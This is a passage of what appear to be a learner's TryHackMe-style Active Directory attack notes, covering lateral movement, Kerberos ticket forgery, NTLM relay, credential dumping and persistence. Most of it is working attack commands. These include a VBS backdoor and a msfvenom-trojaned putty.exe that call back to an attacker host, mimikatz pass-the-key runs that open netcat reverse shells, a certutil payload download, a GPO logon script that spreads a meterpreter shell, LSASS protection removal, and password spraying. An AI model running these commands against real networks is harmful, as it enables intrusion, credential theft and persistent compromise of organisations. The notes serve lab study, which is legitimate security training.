winrs.exe -r:THMIIS.za.tryhackme.com cmd
```
now we get the access of the user we used the NTLM hash of

#### ==🔵Abusing User Behavior==

##### Abusing Writable Shares

if an attacker can modify a file stored on a shared network folder, they may be able to trick another user into running malicious code when that user opens the file.
###### Backdooring .vbs Scripts

As an example, if the shared resource is a VBS script, we can put a copy of nc64.exe on the same share and inject the following code in the shared script:

```shell-session
CreateObject("WScript.Shell").Run "cmd.exe /c copy /Y \\10.10.28.6\myshare\nc64.exe %tmp% & %tmp%\nc64.exe -e cmd.exe <attacker_ip> 1234", 0, True
```

This will copy nc64.exe from the share to the user's workstation `%tmp%` directory and send a reverse shell back to the attacker whenever a user opens the shared VBS script.
###### Backdooring .exe Files

If the shared file is a Windows binary, say putty.exe, you can download it from the share and use msfvenom to inject a backdoor into it. The binary will still work as usual but execute an additional payload silently. To create a backdoored putty.exe, we can use the following command:

```shell-session
msfvenom -a x64 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=<attacker_ip> lport=4444 -b "\x00" -f exe -o puttyX.exe
```

The resulting puttyX.exe will execute a reverse_tcp meterpreter payload without the user noticing it. Once the file has been generated, we can replace the executable on the windows share and wait for any connections using the exploit/multi/handler module from Metasploit.
##### RDP hijacking

Rdp first into an admin user 
```
xfreerdp /v:thmjmp2.za.tryhackme.com /u:t2_eileen.hall /p:Higgins1980 /cert:ignore /dynamic-resolution
```

open admin command prompt 

if we currently are admin only , we need to get to system 
```
C:\tools>whoami
za\t2_eileen.hall
```
now we try `PsExec64.exe`
```
PsExec64.exe -s cmd.exe
```
click on agree
we get system shell


To list the existing sessions on a server, you can use the following command:
```
query user
```
To connect to a session, we will use tscon.exe and specify the session ID we will be taking over, as well as our current SESSIONNAME.
```
tscon 2 /dest:rdp-tcp#89
#tscon <ID of the user name of which we want to hijack rdp session of> /dest:<Current SESSIONNAME>
```
now we get the rdp session of another user
#### ==🔵Pass The Ticket

extract Kerberos tickets and session keys from LSASS memory using mimikatz. The process usually requires us to have SYSTEM privileges on the attacked machine and can be done as follows:
```
.\mimikatz.exe  
```

```shell-session
mimikatz # privilege::debug
mimikatz # sekurlsa::tickets /export
```

see what all tickets we've got 
```
exit 
dir
```

Once we have extracted the desired ticket, we can inject the tickets into the current session with the following command:
now copy the full ticket name as paste : 
it should be `@krbtgt`
```shell-session
mimikatz # kerberos::ptt [0;427fcd5]-2-0-40e10000-Administrator@krbtgt-ZA.TRYHACKME.COM.kirbi
```

for ex to open a cmd of another another computer 
The `-r` option specifies the remote computer name, not the username.
```
winrs.exe -r:THMIIS.za.tryhackme.com cmd
```

you can use to see what all tickets are injected into the memory : 
```
klist 
```

#### ==🔵Overpass-the-hash / Pass-the-Key

uses a user's password-derived cryptographic key instead of knowing the actual password.
This kind of attack is similar to Pass-the-hash but applied to Kerberos networks.

```
.\mimikatz
```

We can obtain the Kerberos encryption keys from memory by using mimikatz with the following commands:
```shell-session
mimikatz # privilege::debug
mimikatz # sekurlsa::ekeys
```

Depending on the available keys, we can run the following commands on mimikatz to get a reverse shell via Pass-the-Key (`nc64` is already available in THMJMP2 for your convenience):

**If we have the RC4 hash:**
```shell-session
mimikatz # sekurlsa::pth /user:Administrator /domain:za.tryhackme.com /rc4:96ea24eff4dff1fbe13818fbf12ea7d8 /run:"c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 5556"
```

**If we have the AES128 hash:**
```shell-session
mimikatz # sekurlsa::pth /user:Administrator /domain:za.tryhackme.com /aes128:b65ea8151f13a31d01377f5934bf3883 /run:"c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 5556"
```

**If we have the AES256 hash:**
```shell-session
mimikatz # sekurlsa::pth /user:Administrator /domain:za.tryhackme.com /aes256:b54259bbff03af8d37a138c375e29254a2ca0649337cc4c73addcd696b4cdb65 /run:"c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 5556"
```

To receive the reverse shell, we should run a reverse listener on our AttackBox:
```shell-session
user@AttackBox$ nc -lvp 5556
```

Just as with PtH, any command run from this shell will use the credentials injected via mimikatz.

### ==🟢Exploitation

#### ==🔵Exploiting Permission Delegation==

ssh into initial user:
```
ssh za.tryhackme.loc\\max.smith@thmwrk1.za.tryhackme.loc
```
start PowerShell 
```
powershell
```
###### AddMember (Generic write)
```
Add-ADGroupMember "IT Support" -Members "max.smith"
```
check if you are added to the group or not
```
net group "IT Support" /domain
```
you should see your username here 
###### ForceChangePassword
now to get the usernames of all the people in the tier2 admins
```
Get-ADGroupMember -Identity "Tier 2 Admins"
```
select one username 

choose a new password and enter in a variable
```
$Password = ConvertTo-SecureString "<New.Password.For.User>" -AsPlainText -Force 
```
set it as new password 
```
Set-ADAccountPassword -Identity "<AD.Account.Username.Of.Target>" -Reset -NewPassword $Password
```

Note: If you get an Access Denied error, your permissions have not yet propagated through the domain. This can take up to 10 minutes. The best approach is to terminate your SSH or RDP session, take a quick break, and then reauthenticate and try again. You could also run `gpupdate /force` and then disconnect and reconnect, which in certain cases will cause the synchronisation to happen faster.
```
gpupdate /force
```

now login into the new username with the new password we had set

#### ==🔵Exploiting Automated Relays==

In bloodhound query section (CYPHER) run : 
This query will attempt to find instances where a computer has the "AdminTo" relationship over another computer.
```
`MATCH p=(c1:Computer)-[r1:MemberOf*1..]->(g:Group)-[r2:AdminTo]->(n:Computer) RETURN p`
```
here, server 2 is admin on server 1


now well use The Printer Bug 
for that , first we need to check if these 2 conditions are met or not : 
1. if the Print Spooler service is running on the final target machine 
run in PowerShell : 
```
GWMI Win32_Printer -Computer thmserver2.za.tryhackme.loc
or
Get-PrinterPort -ComputerName thmserver2.za.tryhackme.loc
```
2. SMB signing should not be enforced
on both the targets
```
nmap --script=smb2-security-mode -p445 thmserver1.za.tryhackme.loc thmserver2.za.tryhackme.loc
```
both should be `Message signing enabled but not required`


now the exploit : 
Exploiting Authentication Relays
on kali , start server : 
put ip of server 1 here
```
impacket-ntlmrelayx -smb2support -t smb://<SERVER1 IP> -debug
```

now on our first machine which we have access of :
https://github.com/jtmpu/PrecompiledBinaries/blob/master/SpoolSample.exe
```
.\SpoolSample.exe THMSERVER2.za.tryhackme.loc <kali ip on which server is running>
```
SpoolSample triggers this computer to authenticate to your Kali machine as `THMSERVER2$`.

`ntlmrelayx` receives the authentication attempt and forwards it to THMSERVER1.
Accepts the relayed authentication if the conditions are met, potentially allowing administrative actions.

on our relay server we get hashesh for admin 
```
ServerAdmin:500:aad3b435b51404eeaad3b435b51404ee:3279a0c6dfe15dc3fb6e9c26dd9b066c:::
```
from here our ntlm hash is the last one
```
3279a0c6dfe15dc3fb6e9c26dd9b066c
```
now we login to the server 
```
impacket-psexec ServerAdmin@thmserver1.za.tryhackme.loc -hashes :3279a0c6dfe15dc3fb6e9c26dd9b066c
```
we get shell 

#### ==🔵Exploiting AD Users (post-exploitation)==

if you already have administrative access to `THMSERVER1`, but now you want to obtain a user's credentials

then introduce two techniques:
- Credential hunting: Searching for files that contain stored credentials. (Locate a KeePass database `.kdbx` file in a user's directories.)
- Keylogging: Capturing a user's keystrokes while they interact with the machine.


make a reverse shell 
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<kali ip> LPORT=4444 -f exe -o shell.exe
```
now transfer it to server1 where we had NT AUTHORITY\SYSTEM
```
python -m http.server 80
certutil.exe -urlcache -split -f http://10.150.72.11/shell.exe shell.exe
```
now on kali start listener (dont change anything here)
```
sudo msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST exploitad; set LPORT 4444; exploit"
```

now run shell.exe on the server1 where we had NT AUTHORITY\SYSTEM
```
.\shell.exe
```
we got a shell back 
```
meterpreter > 
```

we enumerate now to find a keypass database
```
C:\Users\Administrator.ZA> cd C:\Users\trevor.local\Documents
C:\Users\trevor.local\Documents> dir
```
we find a `PasswordDatabase.kdbx` here
now see if the file explorer is running
```
meterpreter > ps | grep explorer
Filtering on 'explorer'
Process List
============
 PID   PPID  Name          Arch  Session  User                     Path
 ---   ----  ----          ----  -------  ----                     ----
 3816  3768  explorer.exe  x64   1        THMSERVER1\trevor.local  C:\Windows\explorer.exe
```
migrate to the explorer process of trevor.local
```
meterpreter > migrate 3816
[*] Migrating from 32 to 3816...
[*] Migration completed successfully.
```
we start a keylogger
```
meterpreter > keyscan_start
```
and after some time dump it
```
meterpreter > keyscan_dump
```
we get password dumped for the database

now open the database and enter the password
transfer the database to kali
sudo apt install keepassx
```
keepassxc PasswordDatabase.kdbx
```
we enter password dumpted

If we get error : no nothing from keylogger : 
Gain access to the SERVER1 and establish a meterpreter session
Reset the password of the user trevor.local
```
net user trevor.local Password@123
```
RDP with trevor.local to SERVER1
```
xfreerdp /v:thmwrk1.za.tryhackme.loc /u:trevor.local /p:Password@123 /cert:ignore /dynamic-resolution
```
From the meterpreter session, migrate to the explorer process of trevor.local
Back to the RDP session, logged in as trevor.local, run the two script found in Documents folder and the executable on the Desktop.
It might take some time to work (p.s. I am not sure which of the three files does the trick, hence I executed all of them)
Back on meterpreter shell, check to see if credentials were dumped

#### ==🔵Exploiting Group Policy Objects (GPOs)==

1. In BloodHound, find `svcServMan` and identify its owned GPO.
2. Confirm the GPO applies to `THMSERVER2`.

RDP into THMWRK1
```bash
xfreerdp /v:thmwrk1.za.tryhackme.loc /u:svcServman /p:'Sup3rStr0ngPass\!@' /cert:ignore /dynamic-resolution
```

Open CMD → Launch MMC
```cmd
mmc
```

Add snap-in: File → Add/Remove Snap-in → Group Policy Management → Add → OK

Navigate to GPO: 
Servers → Management Servers → Management Server Pushes → Right-click → Edit

Configure Restricted Groups:
Computer Configuration → Policies → Windows Settings → Security Settings → Restricted Groups → Add Group → `IT Support` → Check Names → OK

Under This group is a member of, add:
- `Administrators`
- `Remote Desktop Users`
Click Apply → OK and wait for the policy to apply.

RDP into THMSERVER2
```bash
xfreerdp /v:thmserver2.za.tryhackme.loc /u:lorraine.gill /p:'Tqeq5262' /cert:ignore /smart-sizing
```
Verify group membership
```cmd
whoami /groups
```

### ==🟢Persistence (Domain admin required)==

==🔴ALL THESE STEPS ONLY AFTER YOU HAVE GOT DOMAIN ADMIN 
i.e DOMAIN CONTROLLER AS NT AUTHORITY\SYSTEM==
#### ==🔵Golden Ticket==

on our kali attacker machine : 
```
cd /usr/share/doc/python3-impacket/examples
```

to get the `Primary Dns Suffix` : 
`target_ip` = domain controller ip
```
python3 wmiexec.py domain/username:password@target_ip ipconfig /all
```

to get domain SID
```
python3 lookupsid.py <Primary Dns Suffix we got>/<username of user>:<Password of user>@<DC IP>
```

now we need `krbtgt` NT hash 
```
python3 secretsdump.py <Primary Dns Suffix>/<username>:<Password>@<DC IP> -just-dc-user krbtgt
```
well use only the NT hash from here ; which is the last one (krbtgt:)

now we will make the golden ticket
```
sudo python3 ticketer.py -domain <Primary Dns Suffix> -domain-sid S-1-5-21-15098949982252412482-3710614348 -nthash a7f6607449f2621e1adf437eaf6b2397 Administrator
```

now we need to inject this ticket into the memory LSASS
```
export KRB5CCNAME=Administrator.ccache
```

add the dc ip and dc hostname
```
gedit /etc/hosts
```

now interact with the domain without authentication
```
python3 wmiexec.py -k -no-pass -dc-ip <DC IP> <DC HOSTNAME> <command to run ex.whoami>
```
we got access of domain controller 
it doesn't even check if the username we are impersonating even exists or not 
Mitigations: Change the krbtgt account password TWICE. 

#### ==🔵Credentials Dump of all accounts (DCSync)==

==🔴Requirements : You need domain admin credentials/domain admin access beforehand==

DCSync is an attack that tricks Active Directory into sharing password hashes by pretending to be a Domain Controller (DC) performing replication.

run mimikatz
```
.\mimikatz.exe 
```

to have mimikatz store everything we do in this file
```
log sample.txt
```

choose a username to dump the credentials of 
```
lsadump::dcsync /user:<username>
# lsadump::dcsync /domain:za.tryhackme.loc /user:<username>
```
if we have to do it for all the users : 
```
lsadump::dcsync /all
```

if we exit and see the contents to the file we saved it to :
```
mimikatz # exit
dir 
sample.txt
```

now we can transfer it back to our attacker machine kali  so save a copy of the users credentials
Kali:
```bash
sudo systemctl start ssh
```
Windows PowerShell:
```powershell
scp C:\path\to\file.txt kali@<KALI_IP>:/home/kali/
```

find a value
```
cat sample2.txt | grep "krbtgt" -C 10
#print 10 line before and after as well
```

#### ==🔵Silver and Golden Tickets==

==🔴we need admin to run mimikatz==

command for both golden tickets and silver ticket is same
just note that in silver ticket , it has a parameter for a service name
but golden ticket doesn't has a service parameter

==🔴if SID and hashes not available , do first the earlier method of `DCSync`==
##### Golden Tickets : 

```
.\mimikatz.exe 
```

from our dcsync , we has the SID of domain , and ntlm hash of `krbtgt`
```
cat sample2.txt | grep krbtgt -C 10
SAM Username         : krbtgt
Object Security ID   : S-1-5-21-3885271727-2693558621-2658995185-502
Object Relative ID   : 502
Credentials:
  Hash NTLM: 16f9af38fca3ada405386b3b57366082
```
only this part : 
```
S-1-5-21-3885271727-2693558621-2658995185
```
not the 502 in last 

Once Mimikatz is loaded, perform the following to generate a golden ticket:
change /domain , /sid , /krbtgt
```markup
mimikatz # kerberos::golden /admin:Administrator /domain:za.tryhackme.loc /id:500 /sid:<Domain SID> /krbtgt:<NTLM hash of KRBTGT account> /ptt
```

our Golden ticket has been generated
to list all generated tickets : 
```
exit
klist
```
now we can give any command impersonating as domain controller and we don't have to do any authentication , it will happen automatically through our golden ticket

##### Silver Tickets :

```
.\mimikatz.exe
```

Mimikatz command to generate a silver ticket:
change /domain , /sid , /target (server name is ending with $) , /rc4 ( $ in end)
```markup
mimikatz # kerberos::golden /admin:Administrator /domain:za.tryhackme.loc /id:500 /sid:<Domain SID> /target:<Hostname of server being targeted> /rc4:<NTLM Hash of machine account of target> /service:cifs /ptt
```
our silver ticket is made

```
exit
klist
```

#### ==🔵Abusing GPOs==

we have to make 2 things 
1. reverse shell which will give callback to our listener
2. bat file which is a logon script

make reverse shell 
```
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=persistad lport=4445 -f exe > kali_shell.exe
```

now make a bat file : this is our logon script 
```
gedit kali_script.bat
```

in this , paste : 
```
copy \\za.tryhackme.loc\sysvol\za.tryhackme.loc\scripts\kali_shell.exe C:\tmp\kali_shell.exe && timeout /t 20 && C:\tmp\kali_shell.exe
```
here m sysvol is the shared folder
and this is the logon script which ill paste there
so whenever the user will login my  reverse shell from `za.tryhackme.loc\sysvol\za.tryhackme.loc\scripts\kali_shell.exe` will be copied to `C:\tmp\kali_shell.exe` anf then waut 20 second and then exeucte the reverse shell

We can use SCP and our Administrator credentials to copy both scripts to the SYSVOL directory:
copy reverse shell to sysvol
```
scp kali_shell.exe za\\Administrator@thmdc.za.tryhackme.loc:C:/Windows/SYSVOL/sysvol/za.tryhackme.loc/scripts/
```
copy bat file
```
scp kali_script.bat za\\Administrator@thmdc.za.tryhackme.loc:C:/Windows/SYSVOL/sysvol/za.tryhackme.loc/scripts/
```

Finally, let's start our MSF listener:
```
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST persistad; set LPORT 4445;exploit"
```

With our prep now complete, we can finally create the GPO that will execute it. You will need to RDP into THMWRK1 and use a runas window running as the Administrator for the next steps.

```
xfreerdp /v:THMWRK1.za.tryhackme.loc /u:administrator /p:tryhackmewouldnotguess1@ /workarea /cert:ignore /smart-sizing
```

GPO Creation  

The first step uses our Domain Admin account to open the Group Policy Management snap-in:
1. open cmd, type MMC and press enter.
2. Click on **File**->**Add/Remove Snap-in...**
3. Select the **Group Policy Management** snap-in and click **Add**
4. Click **OK**

now in our domain , select admin and "create a gpo in this domain"
name it 
right click on it and edit

Group Policy Management Editor:  
1. Under User Configuration, expand **Policies->Windows Settings**.
2. Select **Scripts (Logon/Logoff)**.
3. Right-click on **Logon->Properties**
4. Select the **Scripts** tab.
5. Click **Add->Browse**.
Let's navigate to where we stored our Batch and binary files:
on the file explorer search on top , select : 
```
Network > za.tryhackme.loc > SysVol > za.tryhackme.loc > scripts
```
now well wai ttill someone logins as admin 

if lab , simulate a logon as admin 
change the pass of an admin and login

### ==🟢Credential Harvesting (Admin required)==

==🔴YOU NEED TO BE ADMIN FIRST ON A MACHINE==
#### ==🔵Common Windows Locations==

PowerShell commands history file : 
```
C:\Users\USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

it will give all the "password" strings ; /s for recursively
Local Machine 
```
reg query HKLM /f password /t REG_SZ /s
```

Current User
```
reg query HKCU /f password /t REG_SZ /s
```

enumerate a user : 
switch to powershell 
```
powershell
```
run
```
Get-ADUser -Identity victim -Properties *
```

#### ==🔵Local Windows Credentials==

##### Metasploit's HashDump

using the built-in Metasploit Framework feature, hashdump, to get a copy of the content of the SAM database. The Metasploit framework uses in-memory code injection to the LSASS.exe process to dump copy hashes.
```
meterpreter > getuid
Server username: THM\Administrator
meterpreter > hashdump
```
##### Volume Shadow Copy Service (Method 1 to copy)

open CMD as admin
make a copy of sam and then access it because it is offline file and not in use
```
wmic shadowcopy call create Volume='C:\'
```
to list and confirm that we have a shadow copy
```
vssadmin list shadows
```
The output shows that we have successfully created a shadow copy volume of (C:) with the following path: `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1`.

Now copy both files (sam and system) from the shadow copy volume we generated to the desktop
```
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\sam C:\users\Administrator\Desktop\sam

copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\system C:\users\Administrator\Desktop\system
```

now transfer both file to kali using scp
##### Registry Hives (Method 2 to copy)

Copy both files (sam and system) to desktop : 
```shell-session
reg save HKLM\sam C:\users\Administrator\Desktop\sam

reg save HKLM\system C:\users\Administrator\Desktop\system
```

now transfer both file to kali using scp
##### DeCrypt both the sam and system files : 

DeCrypt : 
```
impacket-secretsdump -sam sam -system system LOCAL
```

#### ==🔵Extracting Creds From LSASS Dump==

we will use mimikatz
```
.\mimikatz.exe
privilege::debug
```
run : 
```
mimikatz # sekurlsa::logonpasswords
```

if you get this error : `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)` 
Then : 
download `mimidrv.sys` and `mimilib.dll` also to same folder of mimikatz `mimikatz.exe` (https://github.com/ParrotSec/mimikatz/tree/master/x64)

load some drivers in mimikatz which will remove LSA protection from LSASS
```
mimikatz # !+
```
remove protection
```
!processprotect /process:lsass.exe /remove
```
run : 
```
mimikatz # sekurlsa::logonpasswords
```

now you can create LSASS dump file also 
open task manager > details (on top) > find `lsass.exe` > right click > create dump file
it wil be created to C:\Users\thm\AppData\Local\Temp\lsass.DMP
```
cd C:\Users\thm\AppData\Local\Temp\
dir
```
#### ==🔵Windows Credential Manager==
##### Accessing Credential Manager : 

list the current windows vaults available in the Windows target : 
```
vaultcmd /list
```
By default, Windows has two vaults, one for Web and the other one for Windows machine credentials.

check if there are any stored credentials in the Web Credentials vault : 
```
VaultCmd /listproperties:"Web Credentials"
```

The output shows that we have one stored credential in the specified vault. Now let's try to list more information about the stored credential : 
```
VaultCmd /listcreds:"Web Credentials"
```
No. `VaultCmd /listcreds:"Web Credentials"` does not reveal the password.
##### Credential Dumping

Use PowerShell Scripts [Get-WebCredentials.ps1](https://github.com/samratashok/nishang/blob/master/Gather/Get-WebCredentials.ps1)

username and password for accessing the internal application : 
run one by one : 
```
powershell -ex bypass
Import-Module C:\Tools\Get-WebCredentials.ps1
Get-WebCredentials
```

##### RunAs

By providing the `/list` argument, we can show all stored credentials, or we can specify the credential to display more details `/list:computername`.

this will show all the Currently stored credentials:
```
cmdkey /list
```

use runas to execute Windows applications as the `<username>` :
```
runas /savecred /user:THM.red\thm-local cmd.exe
```

##### Mimikatz

```
.\mimikatz.exe
privilege::debug
sekurlsa::credman
```

#### ==🔵Extracting Creds From Domain Controller== 

dump Domain Controller Hashes locally and remotely.
New Technologies Directory Services (NTDS) is a database containing all Active Directory data, including objects, attributes, credentials, etc.
##### Local Dumping (No Credentials)

This is usually done if you have no credentials available but have administrator access to the domain controller.

To successfully dump the content of the NTDS file we need the following files:
- C:\Windows\NTDS\ntds.dit
- C:\Windows\System32\config\SYSTEM
- C:\Windows\System32\config\SECURITY

Dumping the content of the NTDS file from the Victim Machine
```shell-session
powershell "ntdsutil.exe 'ac i ntds' 'ifm' 'create full c:\temp' q q"
```

Now, if we check the `c:\temp` directory
```
cd c:\temp
dir
```
we see two folders: Active Directory and registry, which contain the three files we need. Transfer them to Kali

Kali:
```bash
sudo systemctl start ssh
```
For a directory :
```
scp -r "C:\temp\Active Directory" kali@192.168.163.199:/home/kali/Downloads/
scp -r "C:\temp\registry" kali@192.168.163.199:/home/kali/Downloads/
```

Extract hashes from NTDS dumped memory file Locally
```
impacket-secretsdump -security SECURITY -system SYSTEM -ntds ntds.dit local
```

##### Remote Dumping (With Credentials)(DC Sync)

This is usually done if you have credentials available for for users with administrative access to a domain controller
```
impacket-secretsdump -just-dc THM.red/<AD_Admin_Username>@10.49.178.221
```
it will prompt for entering the password

#### ==🔵Local Administrator Password Solution (LAPS)(low probabilty)== 

The goal is to discover which account is allowed to read the LAPS password and which computer's password it can retrieve.

First, check if LAPS is installed in the machine : 
```
dir "C:\Program Files\LAPS\CSE"
```
Check if `AdmPwd.dll` is present . If yes , next 

find which AD organizational unit (OU) has the "All extended rights" attribute that deals with LAPS i.e which OU has the permission to read the password
switch to powershell
```
Find-AdmPwdExtendedRights -Identity THMorg
```

The output shows that the `THMGroupReader` group in `THMorg` has the right access to LAPS. Let's check the group and its members.
```
net groups "THMGroupReader"
```
see the "Members" it has

We found that the `bk-admin` user is a member of `THMGroupReader`
so in order to get the LAPS password, we need to compromise or impersonate the bk-admin user. 

so now we change the password of the user we found out 
open cmd as admin
```
net user <username> <new password> /domain
net user bk-admin Password@123 /domain
```

now we runas (login) into the user
```
runas /user:bk-admin cmd.exe
```

now in the new terminal that opens 
switch to powershell
```
Get-AdmPwdPassword -ComputerName creds-harvestin
```
#### ==🔵AS Rep Roasting== 

first make a list of usernames in 
```
nano users.txt
```

change dc ip and domain name
```
impacket-GetNPUsers -dc-ip 10.48.165.220 thm.red/ -usersfile users.txt
```
we have got the as-rep of one user `victim`

# ==🟣Active Directory NEW==

## ==🔴Methodology :==

KEEP MAKING REPORT OF ALL STEPS
AND KEEP TAKING AS MANY SCREENSHOTS AS YOU CAN
screenshot of flags with ip and upload them also on site

==🔴YOU CAN ALSO GAIN DOMAIN ADMIN FIRST AND THEN FROM THERE RDP/WINRM INTO THE CLIENT 1 AND 2 INDIVIDUALLY AS WELL IN AN INTERACTIVE SHELL AND THEN RETRIEVE THE FLAGS AS WELL==

KEEP A MAIN NOTE OF ALL THE CREDENTIALS YOU KEEP GETTING 
Format :
```
ip1
ip2
ip3

domain name 

initial username
initial password

new user
new pass

all other details/privileges you keep finding
```

------

(CAN SKIP)
IF YOU ONLY HAVE THE SUBNET AND NOT THE IPS OF ALL MACHINES
find out the route where the machines are : 
```
ip route
```
check the `eth0` interface for the subnet

then get the machines IPs in the subnet and their names :
```
netexec smb ipslist.txt
OR
netexec smb 10.0.2.0/24
#can change protocols as well , like rdp or ldap
#you can do it for an ip list or a whole subnet
```
you will get the machine names , IP , DC IP , and domain name

IMP : 
If you find only 1 machine , and other 2 you don't get :
that means you have to do pivoting in this set
do pivoting using socks and chisel

--------

==🔵For pivoting sets : ==
login using rdp or winrm and check : 
```
ipconfig
```
You will find 2 interfaces : 
```
Ethernet adapter Ethernet:

IPv4 Address         10.0.2.7
Subnet Mask          255.255.255.0
Default Gateway      10.0.2.1

----------------------------------

Ethernet adapter Ethernet 2:

IPv4 Address        10.0.0.8
Subnet Mask         255.255.255.0
Default Gateway     10.0.0.138
```

OR 

```
Get-NetIPAddress | Select-Object InterfaceAlias,IPAddress,PrefixLength
```
output : 
```
InterfaceAlias               IPAddress                              PrefixLength
--------------               ---------                             ------------
Ethernet 2                    10.0.0.8                                       24
Ethernet                      10.0.2.7                                       24
```
From the `PrefixLength` we get the subnet also , 
so from here we get : 
so it will become : (make the last digit 0 if its /24)
```
10.0.0.0/24    #this is our external network range which we are able to reach
and
10.0.2.0/24    #this is the internal network range which we have to port forward to
```

Also check if internally is any port 8080 , 8000 open : 
```
netstat -ano | findstr /i listen
```
Should be like `TCP 0.0.0.0:8080`

NOW 
Set up port forwarding

use Ligolo (preffered)

If using chisel with socks :
now run any command as 
```
proxychains -q <COMMAND>
```
check for : 
```
proxychains -q netexec smb 10.0.2.0/24
```



----

IMP : (CAN SKIP)
add all the three ips to /etc/hosts
```
sudo nano /etc/hosts
```
paste :
```
ip1 <DOMAIN NAME>
ip2 <DOMAIN NAME>
ip3 <DOMAIN NAME>
```

----

If you have the IPs of all individual machines : 
add them to a list : 
```
nano ipslist.txt
```
run : 
```
netexec smb ipslist.txt
```
you will get the machine names , IP , DC IP , and domain name
IMP : 
If you find only 1 machine , and other 2 you don't get :
that means you have to do pivoting in this set

------

START NMAP ON ALL MACHINES , THEN GO
Nmap scan all the machine ip's you got : 
```
sudo nmap --min-rate 10000 -sCV -p- -Pn <IP>
```
Do it in individual terminals
run nmap scans on all 3 IPs individually
you will find from nmap scans on the machines , if another port tell you `rdp-ntlm-info:`
If it is using non default rdp port

or you can do on all ips together
```
sudo nmap --min-rate 10000 -sCV -p- -Pn -iL ipslist.txt
```

-------

get all usernames through ldap
using initial credentials you got
```
netexec ldap <DC IP> -u lparker -p '!!abbylvzsvs2k6!' --users
or
netexec smb <DC IP> -u lparker -p '!!abbylvzsvs2k6!' --users
```
check descriptions also
put all usernames in a list
see other ldap commands also

------

Spray initial credentials for access to all machines you have access to : 

So no list here initially , only 'username' and 'password' for initial creds

```
netexec smb <IPlist> -u usernamelist -p passwordlist --continue-on-success
# | grep -vi STATUS_LOGON_FAILURE
```
and winrm : 
```
netexec winrm <IPlist> -u usernamelist -p passwordlist --continue-on-success
```
and rdp : 
```
netexec rdp <IPlist> -u usernamelist -p passwordlist --continue-on-success
# if it uses a non default port (from nmap scans rdp) ; add in last : --port 13389
```
login if you got rdp

----

check smb shares : 
```
netexec smb <IPlist> -u usernamelist -p passwordlist --shares
```
check for non default shares

-------

collect data for bloodhound 
```
cp <path to zip> .
#to copy it in current folder
```

run bloodhound

If you are doing

mark initial access user as owned

queries : 
1. see all domain admins : note down the domain admins names
2. users with dc-sync privleges
3. all kerberoastable users
4. as-rep roastable users
5. shortest path from owned objects
6. shortest path to domain admins
7. on profile of owned account , check for outbound object control
8. see if the user is a member of BACKUP OPERATOR

-----

Clock skew error :
```
rdate -n <DC IP>
```

----

Check manually also even if bloodhound doesn't show anything :

do kerberoasting (if found)
crack hash
update username and password list with new username and password

do as-rep roasting (if found)
crack hash

If you found credentials for `sql_svc` :
It provides access to the Microsoft SQL Server
Refer to Initial Acess > MSSQL 
login to the sql db on that client IP

==🔴update username and password list with new username and password==

-----

Keep ==🔴updating username and password list with new username and password==

-------

again spray the new list of usernames and passwords 
on smb , winrm , rdp
(see above commands)

see which new machine we get access to 
with which new username

and login

-----

password spray initial creds for all 3 ips 
make a list of ips and usernames and passwords
```
nano ips
nano allusernames
nano allpasswords
```
for both winrm and rdp login
and smb also 

---

In the logged in user : 

```
whoami /all 
```
then
run powerup
if in winrm , powerup doest run , then run `PrivescCheck`

try the priv esc vectors it gives 

--------

Once you login to any user on any machine 
check for local accounts also present on that machine : 
Remember that local accounts and domain accounts are different authentication identities.

This displays local accounts :
```
net user
```
This displays domain accounts :
```
net user /domain
```

Test local authentication
On Kali , test the known local password::
```
netexec smb ips -u <local username> -p <passwrds> --local-auth
```
CLIENT-1 returns `Pwn3d`.
This confirms `<local username>` is a local administrator on CLIENT-1.

-------

Password reuse is absolutely a thing.
Find a new username or password? Respray, especially with netexec (nxc) on Windows.
And remember, spray usernames as passwords.

---

password spray the new username and passwords for all 3 ips 
for both winrm and rdp login

----

login to user
if xfreerdp not working , run remmina

-----

AFTER YOU GET A
==🔴SYSTEM SHELL OR ADMIN==
ON EVERY MACHINE , REMOTELY DUMP HASHES : 

now we can dump hashes
first the user you have access on that machine to the administrators group
```
net localgroup administrators <USERNAME> /add
```
check if it got added to admins on that machine (should show pwned!)
```
netexec smb iplist.txt -u 'username' -p 'password'
```

after you dump hashes of one machine , 

see if you get any DC user like : 
```
HACK-ACADEMY.LOCAL/price
```

Crack the lsa (mcash hash) 

==🔴update username and password list with new username and password==

password spray for login to rdp or winrm for all other ips
see above commands for all 3 , smb , winrm and rdp
Then login to the dc using evil-winrm or rdp

then move on to other IP you have the login creds of 
then dump that machine hashes 
then next one 
THEN PASSWORD SPRAY ON EVERY IP using smb first

-------

On bloodhound , check for all all usernames (and pass) you got 
Check `Members of`
if it is part of any `Sync` group 
then try DC SYNC

Domain Admin membership is not required for DCSync.
An account with the necessary directory replication rights can perform it too.

ALSO 

check if owned user is part of backup operators group

--------

DONT STOP AT BEING THE LOCAL ADMIN ON THE DC

YOU NEED TO BE USERNAME AS `Administrator on the DC`

Then from the local admin , go to `SeBackup/SeRestore Privilege` exploit and then do `(To Get Local Admin Hash)(only for local users)`

Then dump ntds hashes from `Dump All Hashes Remotely` section

capture flags

--------

then login to the user on the other machine you got creds of 
```
whoami /all
``` 

----

then again get hashes
crack hashes 

login to the new users

priv esc if not already 

then again dump hash's 

check if you get the hash of any domain users (see on bloodhound all domain usernames)

------

check if it says `pwned or not` i.e if the `user` is admin already on a machine or not
```
netexec smb iplist.txt -u 'username' -p 'password'
```

-------

If password dumping and spraying doesn't work for all combinations , 

see in bloodhound , 
your owned accounts 
profile 
have outbound control on whom all

**Pay attention if any of your owned users have Outbound Privileges using BloodHound (GenericAll etc.)
double check for asreproastable and kerberoastable users.(run manually also even if bloodhound doesn't show)** 

--------

check powershell history

----

Check in `C:\` folder
No Creds Found?
